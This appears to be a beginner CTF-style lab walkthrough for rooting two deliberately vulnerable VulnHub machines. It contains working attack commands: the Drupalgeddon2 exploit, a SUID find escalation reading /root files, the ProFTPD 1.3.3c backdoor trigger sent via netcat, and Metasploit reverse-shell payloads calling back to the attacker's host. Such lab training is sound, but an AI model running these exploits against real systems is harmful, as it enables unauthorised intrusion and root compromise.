# Level 01: First Blood — Your First Real Roots

- **Difficulty:** Beginner
- **Machines:** DC-1 + Basic Pentesting 1
- **Completed:** 2026-12-24
- **Walkthrough Video:** [DC-1 VulnHub Machine Full CTF Walkthrough (Step by Step)](https://www.youtube.com/watch?v=mYA3mK5XE3E)

## Tools & Flags Used
| Tool | Key Flags | Purpose |
| :--- | :--- | :--- |
| `nmap` | `-sn, -sV, -p-` | Start simple: -sn finds live IPs; -sV shows software versions; only add -p- later if you suspect hidden high ports. |
| `curl` | `-s, -I` | Downloads a web page right inside your terminal (-I shows headers only). |
| `searchsploit` | `<app name>` | Searches Kali's built-in Exploit-DB archive offline. Use -m <ID> to copy an exploit into your current folder. |
| `nc (netcat)` | `-lvnp 4444` | Opens a listening port on Kali so a target can send a shell back to you. |
| `find` | `/ -perm -4000 2>/dev/null` | Finds SUID binaries (programs that run with root's power). |
| `msfconsole` | `search, use, set, run` | Metasploit CLI. Great to learn alongside manual exploits (allowed on CPTS!). |
| `Nessus Essentials` | `Free 16 IPs` | Corporate vulnerability scanner — optional job-prep bonus after rooting manually. |

## Hands-On Exploitation Walkthroughs
### Machine 1 — DC-1 (192.168.56.102)
**Goal:** Find Drupal 7 → Manual RCE with 44449.rb → Read root flag using SUID find

- [x] **Make a clean folder & find DC-1's IP** — Open a terminal inside Kali. First create a folder for DC-1 so your files stay neat, then do a quick ping sweep to find which IP belongs to DC-1.

```bash
mkdir -p ~/lab/dc1 && cd ~/lab/dc1
sudo nmap -sn 192.168.56.0/24
```
  - *What you see:* You will see 4 live hosts: .1 (your laptop), .100 (DHCP), .101 (your Kali), and .102 (DC-1).
  - *Why & next:* Now we know our target is 192.168.56.102. Next, let's check which ports and software versions are running on it.

- [x] **Run a simple Nmap scan (just 1 flag!)** — In the same terminal, scan DC-1 with -sV so Nmap tells you both open ports AND software versions. No scary extra flags needed!

```bash
nmap -sV 192.168.56.102
```
  - *What you see:* You will see 3 open ports: 22 (OpenSSH), 80 (Apache HTTP web server), and 111 (rpcbind).
  - *Why & next:* Port 80 means there is a website! Next, let's open it and find out what software runs that website.

- [x] **Open the website & check what CMS it uses** — Open Kali Firefox and visit http://192.168.56.102. You can also check the headers and HTML meta tag from your terminal using curl.

```bash
curl -s http://192.168.56.102/ | grep -i generator
whatweb http://192.168.56.102/
```
  - *What you see:* You will see a login page in the browser, and your terminal will clearly print 'Drupal 7'. (Note: /CHANGELOG.txt returns 404 on DC-1 — totally normal!)
  - *Why & next:* We found Drupal 7! Now let's ask Kali's offline exploit database if Drupal 7 has a known remote code execution bug.

- [x] **Find the Drupal 7 exploit & copy it here** — Run searchsploit to list Drupal 7 exploits, copy exploit #44449 (Drupalgeddon2, a Ruby script) into your ~/lab/dc1 folder, and install its missing helper library (ruby-highline).

```bash
searchsploit drupal 7
searchsploit -m 44449
sudo apt install -y ruby-highline
```
  - *What you see:* You will see a list including 'php/webapps/44449.rb', then confirmation that 44449.rb was copied and ruby-highline installed cleanly.
  - *Why & next:* Now we have the real exploit sitting right inside our folder. Let's run it against DC-1!

- [x] **Run the exploit & verify you got inside!** — Execute 44449.rb with DC-1's URL. When the prompt 'DC-1>>' appears, type 'id' and press Enter.

```bash
ruby 44449.rb http://192.168.56.102
# After DC-1>> appears, type:
id
```
  - *What you see:* It will say 'Wrote to the web root!' and give you a 'DC-1>>' prompt. Typing 'id' prints: uid=33(www-data).
  - *Why & next:* Congratulations — you just broke into DC-1 manually! Right now you are only a low-privileged web user (www-data). Next, let's look around for flags and a way to become root.

- [x] **Read Flag 1 & check for misconfigured SUID files** — Stay right inside the DC-1>> prompt. Read flag1.txt inside /var/www, then list all Linux programs that run with root permission (SUID bit).

```bash
cat /var/www/flag1.txt
find / -perm -4000 -type f 2>/dev/null
```
  - *What you see:* Flag 1 gives a clue about the CMS config file (settings.php). The second command lists normal programs like /bin/passwd, PLUS one unusual one: /usr/bin/find!
  - *Why & next:* /usr/bin/find should NEVER have root SUID permissions! Because it does, anything we tell 'find' to execute runs as ROOT.

- [x] **Prove ROOT & read the final flag!** — Stay inside DC-1>>. Tell /usr/bin/find to run 'id' and then 'cat /root/thefinalflag.txt'. (Note: we skip '/bin/sh -p' because old Debian's dash shell throws 'Illegal option -p'.)

```bash
find /var/www -maxdepth 0 -exec id \;
find /var/www -maxdepth 0 -exec cat /root/thefinalflag.txt \;
```
  - *What you see:* First line shows euid=0(root)! Second line prints the final congratulations flag straight from /root/!
  - *Why & next:* You officially owned DC-1 start to finish manually. Now let's lock in the exact same habit on Machine 2: Basic-Pentesting-1!

---

### Machine 2 — Basic Pentesting: 1
**Goal:** Simple Nmap → Find ProFTPD 1.3.3c Backdoor → Direct Root Shell in 2 Minutes!

- [x] **Start Basic-Pentesting-1 in VirtualBox & find its IP** — Open VirtualBox on Windows, click 'Basic-Pentesting-1', and click Start (wait ~30 sec to boot). Then open a Kali terminal and sweep your lab subnet.

```bash
sudo nmap -sn 192.168.56.0/24
```
  - *What you see:* You will see a NEW IP address (usually 192.168.56.103 — check whichever one isn't .1, .100, .101, or .102!).
  - *Why & next:* Write down that IP. In the next step we run a simple Nmap version scan on it.

- [x] **Run simple Nmap version scan** — Replace <BP1_IP> with the IP you just found in Step 1.

```bash
nmap -sV <BP1_IP>
```
  - *What you see:* You will see 3 open ports: 21 (ProFTPD 1.3.3c), 22 (OpenSSH), and 80 (Apache HTTP).
  - *Why & next:* Look closely at port 21: ProFTPD 1.3.3c! That specific version is famous for having a literal hacker backdoor hidden inside it.

- [x] **Confirm the backdoor in searchsploit** — Ask Kali's exploit database about ProFTPD 1.3.3c.

```bash
searchsploit proftpd 1.3.3c
```
  - *What you see:* You will see 'ProFTPD-1.3.3c Backdoor Command Execution'.
  - *Why & next:* Wait — you don't even need a script for this one! Connecting straight with Netcat and sending a secret trigger word gives you instant root.

- [x] **Connect to port 21 & trigger the secret backdoor!** — Connect directly to port 21 using nc. Once you see the '220 ProFTPD' banner, type the exact trigger line 'HELP ACIDBITCHEZ' and press Enter. Then type 'id' and 'whoami'!

```bash
nc -nv <BP1_IP> 21
# Once connected, type:
HELP ACIDBITCHEZ
id
whoami
```
  - *What you see:* There's no fancy prompt after HELP ACIDBITCHEZ — just type 'id' and press Enter, and you will see: uid=0(root) gid=0(root)!
  - *Why & next:* BOOM — instant ROOT! Even better: now peek at http://<BP1_IP>/secret/ in Firefox so you see the hidden WordPress site too!

- [x] **Bonus habit: also peek at the web server on port 80** — Open http://<BP1_IP>/secret/ in Kali Firefox (always check every open port even after winning!).

```bash
curl -sI http://<BP1_IP>/secret/
```
  - *What you see:* You will see a WordPress site — good reminder that real machines often have more than one way in!
  - *Why & next:* Try Bonus A (Metasploit) below for 5 min just to see how fast msfconsole automates both DC-1 and Basic-Pentesting-1, then mark Level 1 Complete!

---

### Bonus A — Metasploit (Compare Speed After Manual Root!)
**Goal:** Learn the 4-word Metasploit rhythm: search → use → set → run

- [x] **Open Metasploit and pop DC-1** — Type each line one at a time inside Kali terminal. This runs the exact same Drupalgeddon2 bug automatically!

```bash
msfconsole -q
search drupal
use exploit/unix/webapp/drupal_drupalgeddon2
set RHOSTS 192.168.56.102
set LHOST 192.168.56.101
set PAYLOAD php/reverse_php
run
```
  - *What you see:* Within ~10 seconds you will see 'Meterpreter session 1 opened!'
  - *Why & next:* Now practice 3 essential Meterpreter commands inside that prompt.

- [ ] **Try the 3 core Meterpreter commands** — Type these inside the 'meterpreter >' prompt. Type 'exit' when done to return to msfconsole.

```bash
sysinfo
getuid
shell
```
  - *What you see:* sysinfo shows OS details, getuid shows www-data, and shell drops you into a normal Linux prompt!
  - *Why & next:* Remember: press Ctrl+Z to background any session, and type 'sessions -i 1' to jump right back.

- [x] **Pop Basic-Pentesting-1 via Metasploit** — Back at the 'msf6 >' prompt, switch to the ProFTPD backdoor module (replace <BP1_IP>).

```bash
use exploit/unix/ftp/proftpd_133c_backdoor
set RHOSTS <BP1_IP>
set PAYLOAD cmd/unix/reverse_perl
set LHOST 192.168.56.101
run
```
  - *What you see:* Prints 'Command shell session opened' directly as root!
  - *Why & next:* That's 90% of everyday Metasploit! Same 4 words every time: search, use, set, run.

---

### Bonus B — Nessus Essentials (Free Job-Prep Scanner)
**Goal:** Install Free 16-IP Nessus → Scan DC-1 → Compare Real Bugs vs Noise

- [x] **Download free Nessus Essentials & install in Kali** — Open Firefox, register at https://www.tenable.com/products/nessus/nessus-essentials for your free activation code, and download the Debian/Ubuntu amd64 .deb file into ~/Downloads.

```bash
sudo dpkg -i ~/Downloads/Nessus-*.deb
sudo systemctl enable --now nessusd
```
  - *What you see:* Service starts cleanly and listens locally on port 8834.
  - *Why & next:* Open the Nessus dashboard in Firefox.

- [x] **Open dashboard & run a Basic Network Scan on DC-1** — Visit https://127.0.0.1:8834, accept the warning, choose 'Nessus Essentials', paste your code, then click 'New Scan → Basic Network Scan' and enter 192.168.56.102.

```bash
firefox https://127.0.0.1:8834 &
```
  - *What you see:* After plugin compilation finishes (~5 min), the scan lists Critical/High/Medium/Info alerts.
  - *Why & next:* Compare Nessus's findings against what you actually exploited manually — that exact judgment gets you hired!


---
*Logged via CPTS Command Center on 2026-12-24.*
